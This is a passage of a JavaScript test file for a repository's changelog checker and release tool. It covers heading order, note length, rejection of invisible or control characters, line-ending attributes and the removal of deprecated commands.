  };
  wrong('# Title\n', /it has no "## Coming release" heading/);
  wrong('## 1.0.0\n\n- One.\n', /line 1: the first heading is "## Coming release"/);
  wrong(good.replace('## 1.9.3', '## Coming release'), /line 14: "## Coming release" is the first heading, and there is one/);
  wrong(good.replace('## 1.9.3', '## 1.10.0'), /line 14: release 1\.10\.0 comes after 1\.10\.0, and the releases stand newest first/);
  wrong(good.replace('## 1.9.3', '## 1.11.0'), /release 1\.11\.0 comes after 1\.10\.0/);
  wrong(good.replace('## 1.9.3', '## v1.9.3'), /line 14: "## v1\.9\.3" is not "## Coming release" and not a release/);
  wrong(good.replace('- Three.', 'Three.'), /line 12: "Three\." is not a note\. Under a heading each note is one line that starts with "- "/);
  wrong(good.replace('- Three.', '- Three,\n  on two lines.'), /line 13: " {2}on two lines\." is not a note/);
  wrong(good.replace('- Three.', '### More'), /line 12: "### More" is not a note/);
  wrong(good.replace('- Three.', '- '), /line 12: "- " is empty/);
  wrong(good.replace('- Three.', '-  Three.'), /starts or ends with a space/);
  wrong(good.replace('- Three.', `- ${'x'.repeat(201)}`), /line 12: "- x{58}\.\.\." has 201 characters, and a note has at most 200/);
  assert.deepEqual(read(good.replace('- Three.', `- ${'é'.repeat(200)}`)).problems, [], 'characters are counted, not bytes');
  // Nothing that moves a cursor, hides text or turns the line around.
  for (const hidden of ['\u001b[2K', '\r', '\t', '\u0085', '\u200b', '\u202e', '\u2028', '\ufeff', '\u{fe0f}', '\u{e0172}', '\u{e0041}', '\u{34f}', '\u{3164}', '\u{115f}']) {
    wrong(good.replace('- Three.', `- Thr${hidden}ee.`), /^line 12: "- Thr\?(\[2K)?ee\." has a control character or one that does not show$/);
  }
  // A checkout may have changed the ends of the lines: the file reads the same.
  assert.deepEqual(read(good.replaceAll('\n', '\r\n')), read(good));
  const many = (count) => `## Coming release\n${Array.from({ length: count }, (_, at) => `- Note ${at}.\n`).join('')}`;
  assert.deepEqual(read(many(20)).problems, []);
  wrong(many(21), /"## Coming release" has 21 notes, and a release has at most 20/);
});

test('the CHANGELOG.md of this repository is in its form, and names the newest release first', () => {
  const { sections, problems } = readChangelog(fs.readFileSync(path.join(repo, 'CHANGELOG.md'), 'utf8'));
  assert.deepEqual(problems, []);
  assert.equal(sections[0].release, null);
  assert.equal(sections[1].release, published.release);
  // Every release since the first numbered one says what it changed.
  for (const { release, notes } of sections.slice(1)) assert.ok(notes.length > 0, `release ${release} has no notes`);
  assert.equal(sections.at(-1).release, '0.3.0');
  if (published.notes) assert.deepEqual(published.notes, sections[1].notes);
});

test('the check holds a pull request to the form of CHANGELOG.md', { skip: nested }, (t) => {
  const copy = copyOrSkip(t);
  if (!copy) return;
  const original = copy.read('CHANGELOG.md');
  for (const [text, reason] of [
    [original.replace('## Coming release\n', '## Coming release\n\nSome words that are not a note.\n'), /CHANGELOG\.md: line \d+: "Some words that are not a note\." is not a note/],
    [original.replace('## Coming release\n', `## Coming release\n\n- ${'long '.repeat(41)}\n`), /starts or ends with a space/],
    [original.replace('## Coming release\n', `## Coming release\n\n- ${'x'.repeat(201)}\n`), /has 201 characters, and a note has at most 200/],
    [original.replace('## Coming release\n', '## Next\n'), /CHANGELOG\.md: line \d+: "## Next" is not "## Coming release" and not a release/],
    [original.replace(`## ${published.release}\n`, ''), /CHANGELOG\.md: the first release under "## Coming release" is .*, and the newest release is/],
  ]) {
    copy.write('CHANGELOG.md', text);
    const { status, text: said } = copy.tool('--check', '--need-tag');
    assert.equal(status, 1, said);
    assert.match(said, reason);
  }
  fs.rmSync(path.join(copy.directory, 'CHANGELOG.md'));
  assert.match(copy.tool('--check', '--need-tag').text, /CHANGELOG\.md is missing/);
  copy.write('CHANGELOG.md', original);
  copy.note('One thing an owner notices.');
  const check = copy.tool('--check', '--need-tag');
  assert.equal(check.status, 0, check.text);
  assert.match(check.text, /CHANGELOG\.md has 1 note\(s\) for the coming release\.\n$/);
});

test('a checkout keeps the line ends of CHANGELOG.md, which is read line by line', () => {
  const said = spawnSync('git', ['check-attr', 'eol', '--', 'CHANGELOG.md', 'adapters/openclaw.md'], { cwd: repo, encoding: 'utf8' });
  if (said.status !== 0) return; // not a clone
  assert.equal(said.stdout, 'CHANGELOG.md: eol: lf\nadapters/openclaw.md: eol: lf\n');
});

test('the check fails while js/src/commands.mjs still declares a form deprecated 30 days ago or more', { skip: nested }, (t) => {
  const copy = copyOrSkip(t);
  const declaration = "name: 'version',";
  assert.equal(copy.read('js/src/commands.mjs').split(declaration).length, 2, 'the declaration of "version" is where this test expects it');
  copy.write('js/src/commands.mjs', copy.read('js/src/commands.mjs').replace(declaration, `${declaration} deprecated: { since: '2020-01-01', instead: '"bwa help"' },`));
  const { status, text } = copy.tool('--check');
  assert.equal(status, 1, text);
  assert.match(text, /js\/src\/commands\.mjs marks "bwa version" deprecated since 2020-01-01, \d+ day\(s\) ago, and still declares it\. A deprecated form is removed 30 days after its "since": remove it in a pull request, with a line in CHANGELOG\.md/);
  // A date within the 30 days passes.
  const recent = new Date(Date.now() - 86_400_000).toISOString().slice(0, 10);
  copy.write('js/src/commands.mjs', copy.read('js/src/commands.mjs').replace("since: '2020-01-01'", `since: '${recent}'`));
  assert.equal(copy.tool('--check').status, 0);
});
